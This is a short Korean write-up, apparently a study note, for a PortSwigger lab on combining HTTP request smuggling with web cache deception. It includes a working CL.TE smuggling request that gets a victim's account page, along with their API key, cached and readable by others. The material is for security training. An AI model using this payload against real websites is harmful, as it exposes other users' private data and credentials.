# HTTP 요청 스머글링으로 웹 캐시 디셉션하기

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-deception)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

요청 스머글링으로 웹 캐시 디셉션.

## 풀이

CL.TE 밀반입으로 피해자의 개인 응답(`/my-account`, API 키 포함)이 정적 리소스처럼 캐시되게 유도한다.

1. 계정 페이지 응답에 anti-caching 헤더가 없음을 확인한다.
2. API 키를 가져오는 요청을 밀반입:

```
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
X-Ignore: X
```

3. 몇 번 반복한 뒤 시크릿 창에서 홈페이지를 연다.
4. Burp의 Search로 "Your API Key"가 어떤 정적 리소스 응답에 섞여 들어갔는지 찾는다(안 보이면 POST 반복 후 강제 새로고침 + 재검색).
5. 피해자의 API 키를 제출한다.

## 포인트

- 밀반입으로 개인 페이지 응답을 캐시 레이어가 "공유 가능한" 응답으로 저장하게 만들어 다른 사용자가 열람 → 캐시 디셉션.
